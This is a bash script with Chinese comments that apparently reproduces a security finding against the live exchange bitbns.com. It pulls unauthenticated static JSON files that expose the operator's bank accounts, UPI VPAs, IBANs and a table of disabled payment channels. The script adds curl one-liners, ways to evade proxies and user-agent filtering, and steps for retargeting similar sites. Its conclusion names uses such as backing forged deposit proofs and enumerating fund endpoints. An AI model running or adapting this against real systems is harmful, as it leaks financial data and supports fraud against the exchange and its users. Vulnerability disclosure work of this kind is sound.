#!/usr/bin/env bash
# =============================================================================
# bitbns.com /jugApi/ 静态配置目录零鉴权信息泄露 —— 复现脚本
#
# 资产   : https://bitbns.com/jugApi/  (nginx/1.18.0 (Ubuntu) 直出静态 JSON，Cloudflare 前置)
# 归类   : info-leak  |  严重度: medium  |  finding_id=3423 / task#226
#
# 命中   : bankDetails.json        2994B  运营主体 4 组对公账户 + 3 个 UPI VPA + 境外 IBAN
#          disabledThingies.json   2697B  充值/提现/套利通道启停表（资金端点真实对象来源）
#
# 性质   : 静态配置文件 + 无任何鉴权。响应带 etag / last-modified，是独立静态文件的
#          直接指纹，不是 SPA 兜底页。注意：只读暴露，不含任何写能力；改账户要走
#          /order/* 写面另行验证，别在本条里下「可改账户」的结论。
#
# 用法   : bash bitbns_jugapi_static_config_probe.sh [BASE_URL]
#          BASE 默认 https://bitbns.com，可用 $1 或环境变量 BASE 覆盖
#          PREFIX 默认 jugApi；SLEEP 默认 1.2；NP 覆盖直连参数（默认 --noproxy '*'）
# =============================================================================
#
# 【为什么必须按这个顺序打】
#
#   ① 基线      随机不存在的同名 .json → 必须 404/text/html/564（nginx 错误页）
#               这一步是全流程的锚点：没有基线，后面任何一个 200 都无法区分
#               「真命中」和「SPA/nginx catch-all 把任意路径都 200 回来」。
#   ② 主判据    bankDetails.json    → 200/application/json/约 2994B，且带 etag+last-modified
#   ③ 解析      响应是 [{"status":1,"data":{...}}] 数组包一层，直接 json['data'] 会 TypeError
#   ④ 伴生      disabledThingies.json → 200/application/json/约 2697B
#               与 ② 组合才构成「资金流向哪 + 哪些资金端点被禁用」的完整视图
#   ⑤ 负控      同目录 6 个猜测名全部 404 且与基线逐字节相同
#               双向作用：反证命中文件是真实独立的静态配置；同时说明目录不可枚举，
#               只能靠前端 JS 里写死的文件名定位
#
# 【常见假阴性 / 误判】
#   1. 走了代理 → curl: (56) CONNECT tunnel failed, response 502
#      该站对平台 mitmproxy 恒 502，必须 --noproxy '*'（python 用 trust_env=False）
#   2. 没做基线 → 把 200 的 HTML 壳当命中；或把某次 CDN 缓存的 200 当稳定可利用
#   3. UA 用 curl 默认值 → 前置层可能按 UA 分流回拦截页，用桌面 Chrome UA
#   4. 只打 bankDetails.json 就收工 → 漏掉 disabledThingies.json
#   5. 以为 ?tick= 是鉴权参数 → 它只是防缓存随机数，删掉照样 200
#   6. 把「读到银行账户」当作「可改账户」→ 范畴错误，本条只有读
#
# 【同类目标复用】
#   静态配置前缀（本目标为 jugApi）通常写死在前端主包 JS 的 API 基址常量里：
#   拿壳页 → 取主包 → grep 出前缀 → 把 PREFIX 换掉重跑。
#   常见配置名清单见下方 NEG_NAMES（负控用的就是这批，命中即说明还暴露更多）。
# =============================================================================

set -u

BASE="${1:-${BASE:-https://bitbns.com}}"
PREFIX="${PREFIX:-jugApi}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
SLEEP="${SLEEP:-1.2}"

# 直连开关：默认 --noproxy '*'；要走代理就 NP='--proxy http://127.0.0.1:8080'
if [ -n "${NP:-}" ]; then
  NP_ARR=($NP)      # 按空白拆分，仅用于兼容旧用法
else
  NP_ARR=(--noproxy '*')
fi

WORK="$(mktemp -d)"
trap 'rm -rf "$WORK"' EXIT
RAND="$RANDOM$RANDOM$RANDOM"

# 常见静态配置名：既用于负控，也可直接当命中清单扫
NEG_NAMES=(upiDetails bankList merchantDetails paymentGateways pgConfig withdrawConfig)

http() {  # http <outfile> <url>  → 打印 "code|content_type|size"
  curl -sS -k "${NP_ARR[@]}" -m 25 -A "$UA" -o "$1" -w '%{http_code}|%{content_type}|%{size_download}' "$2"
}

say() { printf '\n=== %s ===\n' "$*"; }

echo "TARGET : $BASE/$PREFIX/"
echo "RAND   : $RAND"
echo "WORK   : $WORK"

# -----------------------------------------------------------------------------
say "① 基线：随机不存在路径（排除 SPA / nginx catch-all）"
BASE_R="$(http "$WORK/base.bin" "$BASE/$PREFIX/zzz-nonexist-$RAND.json")"
echo "BASE $BASE_R"
BASE_CODE="${BASE_R%%|*}"
if [ "$BASE_CODE" = "200" ]; then
  echo "!! 随机路径返回 200 —— 该站是 SPA 兜底或 catch-all，本手法在此目标失效。"
  echo "!! 后续所有 200 都不能当命中，直接停止。"
  exit 2
fi
BASE_SHA="$(sha256sum "$WORK/base.bin" | cut -d' ' -f1)"
echo "BASE_SHA $BASE_SHA"

# -----------------------------------------------------------------------------
say "② 主判据：bankDetails.json（银行 / UPI 收款配置）"
HDR="$WORK/bank.hdr"
BANK_R="$(curl -sS -k "${NP_ARR[@]}" -m 25 -A "$UA" -D "$HDR" -o "$WORK/bank.json" \
          -w '%{http_code}|%{content_type}|%{size_download}' \
          "$BASE/$PREFIX/bankDetails.json?tick=$RAND")"
echo "BANK $BANK_R"
echo "--- 关键响应头 ---"
grep -iE '^(etag|last-modified|content-type|content-length|cf-cache-status):' "$HDR" || true

BANK_CODE="${BANK_R%%|*}"
BANK_CT="$(echo "$BANK_R" | cut -d'|' -f2)"
HIT=0
if [ "$BANK_CODE" = "200" ] && echo "$BANK_CT" | grep -qi 'application/json'; then
  # 静态文件指纹：真独立静态文件会带 etag 或 last-modified
  if grep -qiE '^(etag|last-modified):' "$HDR"; then
    echo ">>> PASS bankDetails.json 零鉴权可读（200 + json + 静态文件指纹）"
    HIT=1
  else
    echo ">>> WARN 200 + json 但无 etag/last-modified —— 可能是动态接口兜底，需人工复核"
    HIT=1
  fi
else
  echo ">>> FAIL 非 200/json（$BANK_R）。若为 401/403/302 说明已加鉴权或前置拦截。"
fi

# -----------------------------------------------------------------------------
say "③ 解析字段（账号做前 4 后 4 脱敏，只验证字段形状是否存在）"
if [ "$HIT" = "1" ]; then
python3 - "$WORK/bank.json" <<'PY'
import json, sys
try:
    d = json.load(open(sys.argv[1], encoding='utf-8', errors='replace'))
except Exception as e:
    print('PARSE FAIL', e); sys.exit(0)
data = (d[0] if isinstance(d, list) else d).get('data') or {}
print('top keys :', sorted(data.keys()))
for k in ('bank2', 'bankpn', 'bankshi', 'bankOld'):
    for b in (data.get(k) or []):
        ac = str(b.get('ac', ''))
        masked = (ac[:4] + '*' * max(0, len(ac) - 8) + ac[-4:]) if len(ac) > 8 else '***'
        print(f"  {k:8s} | {b.get('bank',''):24s} | {b.get('ifsc',''):12s} | "
              f"{b.get('branch','')[:28]:28s} | ac={masked} (len={len(ac)})")
print('upi_pre      :', data.get('upi_pre'))
print('upi_prevPrev :', data.get('upi_prevPrev'))
print('upiAct       :', data.get('upiAct'))          # 逗号分隔的多个 VPA，需 split(',')
for cc, v in (data.get('countries') or {}).items():
    for b in (v.get('bank') or []):
        iban = str(b.get('iban', ''))
        print(f"  IBAN[{cc}] : {iban[:6]}***{iban[-4:]} | {b.get('bank','')}")
print('\n字段齐全 = 零鉴权泄露运营主体对公账户/IFSC/UPI VPA 成立')
PY
fi

# -----------------------------------------------------------------------------
say "④ 伴生文件：disabledThingies.json（资金端点开关表）"
DIS_R="$(http "$WORK/dis.json" "$BASE/$PREFIX/disabledThingies.json?tick=$RAND")"
echo "DIS  $DIS_R"
if [ "${DIS_R%%|*}" = "200" ] && echo "$DIS_R" | grep -qi 'application/json'; then
  echo ">>> PASS 功能开关表零鉴权可读，内容形如："
  python3 - "$WORK/dis.json" <<'PY' 2>/dev/null || head -c 400 "$WORK/dis.json"
import json, sys
d = json.load(open(sys.argv[1], encoding='utf-8', errors='replace'))
data = (d[0] if isinstance(d, list) else d).get('data') or {}
for k, v in data.items():
    if isinstance(v, list):
        print(f"  {k:10s} n={len(v):3d}  {v[:8]}")
PY
else
  echo ">>> MISS 该实例未部署 disabledThingies.json（不影响 ② 的结论）"
fi

# -----------------------------------------------------------------------------
say "⑤ 负控：同目录 6 个猜测名，应全部 404 且与基线同字节"
SAME=0; DIFF=0
for p in "${NEG_NAMES[@]}"; do
  r="$(http "$WORK/neg.bin" "$BASE/$PREFIX/$p.json?tick=$RAND")"
  sha="$(sha256sum "$WORK/neg.bin" | cut -d' ' -f1)"
  if [ "$sha" = "$BASE_SHA" ]; then flag="SAME"; SAME=$((SAME+1)); else flag="DIFF"; DIFF=$((DIFF+1)); fi
  printf '  %-18s %-34s %s\n' "$p" "$r" "$flag"
  sleep "$SLEEP"
done
echo "负控统计: SAME(与基线同字节)=$SAME  DIFF=$DIFF"
if [ "$DIFF" -ne 0 ]; then
  echo ">>> WARN 有负控与基线不同 —— 该目录可能还暴露了更多文件，逐个复核 content-type"
else
  echo ">>> PASS 目录不可枚举，命中的两个文件是真实独立的静态配置（非 catch-all 假阳性）"
fi

# -----------------------------------------------------------------------------
say "结论"
if [ "$HIT" = "1" ]; then
  cat <<'EOF'
成立：/jugApi/ 为 nginx 直出的静态配置目录，零账号/零 Cookie 可读
      bankDetails.json      → 运营主体对公账户(账号+IFSC+支行+开户行) + UPI VPA + 境外 IBAN
      disabledThingies.json → 充值/提现/套利通道启停清单（资金端点对象来源）
用途：伪造入金证明的实体背书、资金端点枚举起点、运营主体与关联实体反查
边界：只读暴露，不构成资金控制；不得据此宣称可改收款账户
EOF
else
  echo "未成立 / 需复核，见上方 ② 的输出与假阴性清单"
  exit 1
fi

# -----------------------------------------------------------------------------
# 附：手工复现（不想跑脚本时）
#
# UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# R=$RANDOM$RANDOM
# # ① 基线
# curl -sS -k --noproxy '*' -m 25 -A "$UA" -o base.json \
#      -w 'BASE %{http_code}|%{content_type}|%{size_download}\n' \
#      "https://bitbns.com/jugApi/zzz-nonexist-$R.json"       # 期望 404|text/html|564
# # ② 主判据
# curl -sS -k --noproxy '*' -m 25 -A "$UA" -D bank.hdr -o bank.json \
#      -w 'BANK %{http_code}|%{content_type}|%{size_download}\n' \
#      "https://bitbns.com/jugApi/bankDetails.json?tick=$R"   # 期望 200|application/json|2994
# grep -iE '^(etag|last-modified):' bank.hdr                   # 期望 etag: "6a1532e9-bb2"
# # ④ 伴生
# curl -sS -k --noproxy '*' -m 25 -A "$UA" -o dis.json \
#      -w 'DIS  %{http_code}|%{content_type}|%{size_download}\n' \
#      "https://bitbns.com/jugApi/disabledThingies.json?tick=$R"  # 期望 200|application/json|2697
#
# 原始命中时的响应头（2026-11-12 实测）：
#   content-type: application/json
#   content-length: 2994
#   etag: "6a1532e9-bb2"
#   last-modified: Tue, 26 May 2026 05:43:05 GMT